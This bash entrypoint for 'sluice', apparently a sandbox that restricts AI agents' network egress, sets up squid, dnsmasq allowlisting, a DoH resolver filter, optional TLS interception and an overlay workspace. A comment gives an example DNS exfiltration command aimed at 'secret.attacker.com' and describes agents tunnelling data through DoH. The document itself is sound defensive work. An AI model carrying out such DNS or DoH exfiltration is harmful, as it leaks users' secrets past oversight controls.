#!/bin/bash
# Runs as root on container start: bring up the egress filter (squid), lock down the
# network (init-firewall.sh), then idle so sessions can be exec'd in as the sluice user.
set -e

. /usr/local/share/sluice.config.sh 2>/dev/null || true
# SLUICE_RUNTIME_ALLOW (live allowlist from the launcher) wins over the baked copy, so an allowlist
# edit (e.g. `sluice learn`) needs no rebuild. Set-but-empty clears it; unset keeps the baked value.
[ -n "${SLUICE_RUNTIME_ALLOW+x}" ] && SLUICE_ALLOW_DOMAINS="${SLUICE_RUNTIME_ALLOW}"
# Same override semantics for the opt-in TLS-interception (bump) knobs (default off; see below).
[ -n "${SLUICE_RUNTIME_BUMP+x}" ]          && SLUICE_BUMP_DOMAINS="${SLUICE_RUNTIME_BUMP}"
[ -n "${SLUICE_RUNTIME_BUMP_URLS+x}" ]     && SLUICE_BUMP_URLS="${SLUICE_RUNTIME_BUMP_URLS}"
[ -n "${SLUICE_RUNTIME_BUMP_METHODS+x}" ]  && SLUICE_BUMP_METHODS="${SLUICE_RUNTIME_BUMP_METHODS}"
[ -n "${SLUICE_RUNTIME_BUMP_MAX_BODY+x}" ] && SLUICE_BUMP_MAX_BODY="${SLUICE_RUNTIME_BUMP_MAX_BODY}"
# Word-split the config lists (allowlist/bump/dns/state/overlay) on whitespace only, never pathname-
# expand them against / (CWD here): a glob char in an allowlisted domain must not mangle the list.
# Nothing below relies on globbing, so this stays on for the rest of boot.
set -f
# DoH/DoT resolvers are denied even when allowlisted: an agent could tunnel exfil as DNS-over-HTTPS
# to an allowed resolver, bypassing the SNI filter. We do this by FILTERING the denylisted hosts out
# of the splice allowlist (not via squid ssl_bump rules - a doh ACL in the splice rule makes squid
# stare/bump no-SNI/direct-IP connections, breaking the firewall self-test). A removed host isn't in
# allowed_sni/allowed_host -> squid terminates it like any non-allowlisted host. SLUICE_ALLOW_DOH=1
# (or audit) skips the filter. doh-endpoints.txt: exact hosts + leading-dot suffix matches.
drop_doh() {   # stdin = candidate hosts; stdout = those that are NOT a DoH endpoint
  while IFS= read -r h; do
    [ -n "$h" ] || continue
    hl="$(printf '%s' "$h" | tr 'A-Z' 'a-z')"; chl="${hl#.}"   # case-insensitive; chl = bare candidate
    keep=1
    while IFS= read -r e; do
      case "$e" in ''|\#*) continue ;; esac
      eh="${e#.}"
      case "$e" in
        .*) case ".$chl" in *"$e") keep=0; break ;; esac ;;   # candidate is, or sits under, a DoH wildcard
        *)  [ "$chl" = "$e" ] && { keep=0; break; } ;;        # candidate is the exact DoH host
      esac
      # a leading-dot wildcard candidate that COVERS a DoH endpoint host (.adguard.com -> dns.adguard.com)
      case "$hl" in .*) case ".$eh" in *"$hl") keep=0; break ;; esac ;; esac
    done < /etc/squid/doh-endpoints.txt
    [ "$keep" = 1 ] && printf '%s\n' "$h"
  done
}
{
  # Base hosts come from the launcher (already minus any a policy denies); this copy only serves an
  # older launcher that does not pass SLUICE_BASE_HOSTS. Must equal base_domains() (a unit test checks).
  for d in ${SLUICE_BASE_HOSTS-github.com api.github.com codeload.github.com objects.githubusercontent.com registry.npmjs.org registry.yarnpkg.com}; do
    printf '%s\n' "$d"
  done
  for d in ${SLUICE_ALLOW_DOMAINS:-}; do printf '%s\n' "$d"; done
  # Central egress policy hosts (SLUICE_POLICY_URL), fetched + passed by the launcher at run.
  for d in ${SLUICE_POLICY_ALLOW:-}; do printf '%s\n' "$d"; done
} > /etc/squid/allowlist.raw
if [ "${SLUICE_ALLOW_DOH:-}" = 1 ] || [ "${SLUICE_AUDIT:-}" = 1 ]; then
  mv /etc/squid/allowlist.raw /etc/squid/allowlist.txt
else
  drop_doh < /etc/squid/allowlist.raw > /etc/squid/allowlist.txt && rm -f /etc/squid/allowlist.raw
fi

# Audit mode (learn --audit): open egress to ALL HTTP/HTTPS so one run logs every host the app reaches.
# Runtime-only (this container's squid.conf, never the image); ephemeral + cred-stripped; iptables still drops non-HTTP + IPv6.
if [ "${SLUICE_AUDIT:-}" = 1 ]; then
  echo "[sluice] AUDIT MODE: egress OPEN to all HTTP/HTTPS hosts (logging every SNI). Trusted code, no creds." >&2
  sed -i -e 's/^ssl_bump splice allowed_sni$/ssl_bump splice all/' \
         -e 's/^http_access allow allowed_host$/http_access allow all/' /etc/squid.conf
fi

# (IPv6-off + route_localnet are set via --sysctl at docker run; /proc/sys is ro here.)

# squid's transparent-intercept Host-forgery check compares the client's connected IP against squid's
# own DNS of the SNI. For rotating-CDN hosts (Google/Akamai) the two lookups can hit different pool IPs,
# so squid 409s a legit allowlisted host. A shared DNS cache makes both see the same IPs, so it passes.
# Upstream resolvers for dnsmasq. Normally read from the resolv.conf docker set; in read-only mode
# resolv.conf is already 127.0.0.1 (the launcher sets it via --dns, since we can't rewrite it under
# --read-only), so the launcher passes the real upstream(s) in SLUICE_DNS_UPSTREAM instead.
if [ -n "${SLUICE_DNS_UPSTREAM:-}" ]; then
  dns_up="$SLUICE_DNS_UPSTREAM"
else
  dns_up="$(awk '/^nameserver/ { print $2 }' /etc/resolv.conf 2>/dev/null | grep -v ':' | tr '\n' ' ')"
fi
[ -n "$dns_up" ] || dns_up="127.0.0.11"     # docker embedded DNS
printf '%s\n' $dns_up > /run/sluice-dns-upstream   # init-firewall allows these for dnsmasq
{
  echo "no-resolv"                 # never read /etc/resolv.conf (we point it back at us -> loop)
  echo "no-hosts"
  echo "listen-address=127.0.0.1"
  echo "bind-interfaces"
  echo "user=root"                 # wolfi-base has no dnsmasq/nobody user to drop to
  echo "cache-size=2000"
  echo "min-cache-ttl=3600"        # pin pool IPs long enough that client + squid agree
  # Resolution is scoped to the egress allowlist: dnsmasq forwards only allowlisted names (per-domain
  # server= lines in the servers-file, re-read on SIGHUP for `learn`). A non-allowlisted name resolves
  # to a dead SINK, answered LOCALLY and never forwarded upstream - so an agent can't tunnel exfil as
  # DNS labels (dig secret.attacker.com never reaches an off-allowlist nameserver). The sink connection
  # still hits squid via the 80/443 REDIRECT, which logs it as blocked, so `sluice learn`/`doctor`/the
  # receipt can still discover the host. A more specific server=/host/up overrides the sink (`#`) for
  # allowlisted names. stop-dns-rebind drops RFC1918 upstream answers (DNS-rebinding/SSRF into your
  # network). learn --audit and SLUICE_DNS_OPEN=1 keep the old forward-all behaviour.
  if [ "${SLUICE_DNS_OPEN:-}" = 1 ] || [ "${SLUICE_AUDIT:-}" = 1 ]; then
    for u in $dns_up; do echo "server=$u"; done
  else
    echo "stop-dns-rebind"
    echo "rebind-localhost-ok"
    echo "address=/#/192.0.2.1"     # sink for non-allowlisted names (TEST-NET-1, never routed)
    echo "servers-file=/run/dnsmasq-servers.conf"
  fi
  # SLUICE_DNS_AUDIT: log every query to a host-side-readable file so the receipt can surface DNS volume
  # + tunnel patterns (many unique labels under one parent = exfil-as-DNS-labels). dnsmasq runs as root
  # so it can write /var/log/squid (root/squid-owned; uid 1000 can't tamper); log-async batches the
  # writes off the resolver hot path. Detective only - resolution scoping is unchanged.
  if [ "${SLUICE_DNS_AUDIT:-}" = 1 ]; then
    echo "log-queries=extra"
    echo "log-facility=/var/log/squid/dns.log"
    echo "log-async=25"
  fi
} > /run/dnsmasq-sluice.conf       # /run (not /etc) so it works under a read-only rootfs
[ "${SLUICE_DNS_OPEN:-}" = 1 ] || [ "${SLUICE_AUDIT:-}" = 1 ] || /usr/local/bin/sluice-dns-allow
dnsmasq --conf-file=/run/dnsmasq-sluice.conf
# Point client + squid at the dnsmasq cache. Read-only mode already has resolv.conf=127.0.0.1 (--dns).
[ "${SLUICE_READONLY_ROOT:-}" = 1 ] || printf 'nameserver 127.0.0.1\n' > /etc/resolv.conf
ok=0
for _ in $(seq 1 20); do
  if [ -n "$(dig +short +time=1 +tries=1 @127.0.0.1 registry.npmjs.org 2>/dev/null)" ]; then ok=1; break; fi
  sleep 0.25
done
if [ "$ok" != 1 ]; then
  echo "[sluice] FATAL: dnsmasq did not come up on 127.0.0.1:53 - DNS cache unavailable" >&2
  exit 1
fi

# Start squid before the firewall: init-firewall.sh's self-test makes a real request through it.
mkdir -p /etc/squid/ssl /var/log/squid /var/cache/squid /run/squid
# Egress-filter cert. Default: a throwaway splice cert (never presented - we splice, never forge - so
# the published base carries no key). With SLUICE_BUMP_DOMAINS set (scoped TLS interception, opt-in;
# see THREAT_MODEL) the named hosts are decrypted for URL filtering, needing a per-container CA the box trusts.
if [ -n "${SLUICE_BUMP_DOMAINS:-}" ] && [ "${SLUICE_AUDIT:-}" != 1 ]; then
  : > /etc/squid/bumplist.txt; for d in ${SLUICE_BUMP_DOMAINS};   do printf '%s\n' "$d" >> /etc/squid/bumplist.txt; done
  : > /etc/squid/bump-urls.txt; for u in ${SLUICE_BUMP_URLS:-};   do printf '%s\n' "$u" >> /etc/squid/bump-urls.txt; done
  echo "[sluice] TLS interception (bump) ON for: $(tr '\n' ' ' < /etc/squid/bumplist.txt)- everything else still splices." >&2
  if [ ! -f /etc/squid/ssl/squid-cert.pem ]; then
    openssl req -x509 -newkey rsa:2048 -nodes -days 3650 \
      -keyout /etc/squid/ssl/squid-key.pem -out /etc/squid/ssl/squid-cert.pem \
      -subj "/CN=sluice-egress-ca" \
      -addext "basicConstraints=critical,CA:TRUE" \
      -addext "keyUsage=critical,keyCertSign,cRLSign" 2>/dev/null
    chmod 600 /etc/squid/ssl/squid-key.pem
    # Make the box trust the CA. wolfi has no update-ca-certificates: append to the system bundle (this
    # combined file is what SSL_CERT_FILE/REQUESTS_CA_BUNDLE point at; NODE_EXTRA_CA_CERTS gets the bare CA).
    cat /etc/squid/ssl/squid-cert.pem >> /etc/ssl/certs/ca-certificates.crt
  fi
  # Per-host cert forging: init the cert-gen db (the helper creates the dir; the parent must exist).
  [ -d /var/cache/squid/ssl_db ] || /usr/libexec/security_file_certgen -c -s /var/cache/squid/ssl_db -M 4MB >/dev/null 2>&1
  # Turn on dynamic cert generation + the bump ACLs/rules (the static squid.conf stays splice-only).
  # Idempotent: skip if already applied (a container restart re-runs this entrypoint).
  if ! grep -q '^ssl_bump bump bump_sni' /etc/squid.conf; then
    sed -i \
      -e 's#^  generate-host-certificates=off#  generate-host-certificates=on#' \
      -e '/^  generate-host-certificates=on/a sslcrtd_program /usr/libexec/security_file_certgen -s /var/cache/squid/ssl_db -M 4MB\nsslcrtd_children 4' \
      -e '/^acl ssl_tunnel   method CONNECT/a acl bump_sni ssl::server_name "/etc/squid/bumplist.txt"\nacl bump_dom dstdomain        "/etc/squid/bumplist.txt"\nacl bump_url url_regex        "/etc/squid/bump-urls.txt"' \
      -e 's#^ssl_bump splice allowed_sni#ssl_bump bump bump_sni\nssl_bump splice allowed_sni#' \
      /etc/squid.conf
    # Enforce per-URL only when patterns were given; else the bumped host is allowed wholesale (you
    # still get full-URL logging). Patterns should embed the host, scoping them to one bumped host.
    [ -s /etc/squid/bump-urls.txt ] \
      && sed -i 's#^http_access allow allowed_host#http_access deny bump_dom !bump_url\nhttp_access allow allowed_host#' /etc/squid.conf
  fi
  # SLUICE_BUMP_METHODS: restrict the decrypted (bumped) host to an HTTP method allowlist - deny e.g.
  # POST/PUT uploads to it. Because bump_dom is dstdomain it also covers plaintext HTTP to that host.
  # Re-validate the charset in-box (defense in depth; the launcher validates too - these are sed'd in).
  # Idempotent: skip if already applied (a container restart re-runs this entrypoint).
  if [ -n "${SLUICE_BUMP_METHODS:-}" ] && ! grep -q '^acl bump_method ' /etc/squid.conf; then
    _bm=""
    for _m in ${SLUICE_BUMP_METHODS}; do
      case "$_m" in *[!A-Za-z]*) echo "[sluice] WARN: ignoring invalid SLUICE_BUMP_METHODS token '$_m'" >&2; continue ;; esac
      _bm="$_bm $(printf '%s' "$_m" | tr 'a-z' 'A-Z')"
    done
    _bm="${_bm# }"
    if [ -n "$_bm" ]; then
      sed -i -e "/^acl bump_url url_regex/a acl bump_method method $_bm" \
             -e 's#^http_access allow allowed_host#http_access deny bump_dom !bump_method\nhttp_access allow allowed_host#' /etc/squid.conf
      echo "[sluice] bump method allowlist for the decrypted host(s): $_bm" >&2
    fi
  fi
  # SLUICE_BUMP_MAX_BODY: cap request-body bytes (POST/PUT). A global directive, so it also bounds plain
  # HTTP bodies; spliced tunnels are opaque and unaffected. squid returns 413 over the cap. Per-REQUEST,
  # not cumulative (THREAT_MODEL). Numeric re-validated in-box; idempotent on restart.
  case "${SLUICE_BUMP_MAX_BODY:-}" in
    ''|*[!0-9]*) ;;
    *) if ! grep -q '^request_body_max_size ' /etc/squid.conf; then
         printf 'request_body_max_size %s bytes\n' "$SLUICE_BUMP_MAX_BODY" >> /etc/squid.conf
         echo "[sluice] bump request-body cap: $SLUICE_BUMP_MAX_BODY bytes (per request)" >&2
       fi ;;
  esac
else
  # Throwaway splice cert, generated per-container (so the published base image carries no key).
  # We splice (never forge), so it is never presented - it only lets squid bind the ssl-bump port.
  if [ ! -f /etc/squid/ssl/squid-cert.pem ]; then
    openssl req -x509 -newkey rsa:2048 -nodes -days 3650 \
      -keyout /etc/squid/ssl/squid-key.pem -out /etc/squid/ssl/squid-cert.pem \
      -subj "/CN=sluice-egress-filter" 2>/dev/null
    chmod 600 /etc/squid/ssl/squid-key.pem
  fi
fi
chown -R squid:squid /etc/squid/ssl /var/log/squid /var/cache/squid /run/squid 2>/dev/null || true
# -N (single process) avoids flaky SMP/shm startup; squid drops to its own uid after binding.
squid -N &
ok=0
for _ in $(seq 1 40); do
  if (exec 3<>/dev/tcp/127.0.0.1/3130) 2>/dev/null; then exec 3>&- 3<&-; ok=1; break; fi
  sleep 0.25
done
if [ "$ok" != 1 ]; then
  echo "[sluice] FATAL: squid did not come up on :3130 - egress filter unavailable" >&2
  tail -n 20 /var/log/squid/cache.log 2>/dev/null || true
  exit 1
fi

/usr/local/bin/init-firewall.sh

# SLUICE_WORKSPACE=overlay: the host repo is mounted READ-ONLY at /mnt/sluice-orig; seed the writable
# working copy (an anon volume at SLUICE_WORKDIR) from it. The agent works on the copy; the host repo
# is untouched until `sluice apply`. The chown loop below then hands the copy to the sluice user.
if [ "${SLUICE_WORKSPACE:-}" = overlay ] && [ -d /mnt/sluice-orig ] && [ -n "${SLUICE_WORKDIR:-}" ]; then
  # Seed the writable copy from the read-only orig. Capture cp's REAL status (cp -a does partial
  # copies and exits non-zero on per-file errors) - do NOT swallow it with `|| true`.
  cp -a /mnt/sluice-orig/. "$SLUICE_WORKDIR"/ 2>/dev/null && _seed_ok=1 || _seed_ok=0
  # Snapshot the orig file list at seed time. `sluice apply` diffs the working copy against THIS
  # baseline to find box deletions - never the /mnt/sluice-orig bind, which is LIVE: a file the host
  # creates mid-session would otherwise look like a box deletion and be removed from the host repo.
  # DATA-SAFETY GATE: only write the manifest when the seed FULLY succeeded. A short working copy
  # (a file the seed never copied) paired with a complete manifest makes `sluice apply` compute that
  # file as a box deletion and rm it from the HOST repo. On a failed/partial seed, skip the manifest
  # and warn loudly: apply then falls into its safe "no snapshot -> skip deletions" branch.
  if [ "$_seed_ok" = 1 ]; then
    ( cd /mnt/sluice-orig && find . -mindepth 1 | sort ) > /run/sluice-orig-manifest 2>/dev/null || true
  else
    echo "[sluice] WARNING: overlay seed copy was incomplete (cp from /mnt/sluice-orig failed) - the working copy may be missing files. Skipping the apply-safety snapshot so 'sluice apply' will NOT delete host files; re-run 'sluice rebuild' to re-seed." >&2
  fi
fi

# User-writable npm prefix (NPM_CONFIG_PREFIX=/home/sluice/.npm-global) for runtime installs.
mkdir -p /home/sluice/.npm-global
chown sluice:sluice /home/sluice/.npm-global 2>/dev/null || true

# chown the mounted repo (and any persisted SLUICE_STATE_DIRS / SLUICE_OVERLAY_DIRS volumes) to
# sluice when not already (Linux bind mounts keep the host uid; a fresh named volume mounted over a
# bind path is root-owned and never auto-initialized; no-op at uid 1000 / Docker Desktop).
for d in "${SLUICE_WORKDIR:-}" "${SLUICE_GITDIR:-}" ${SLUICE_STATE_PATHS:-} ${SLUICE_OVERLAY_PATHS:-}; do
  if [ -n "$d" ] && [ -d "$d" ]; then
    if [ "$(stat -c %u "$d" 2>/dev/null || echo 0)" != 1000 ]; then
      chown -R sluice:sluice "$d" 2>/dev/null || true
    fi
  fi
done

echo "[sluice] ready. exec sessions as the sluice user."
exec sleep infinity
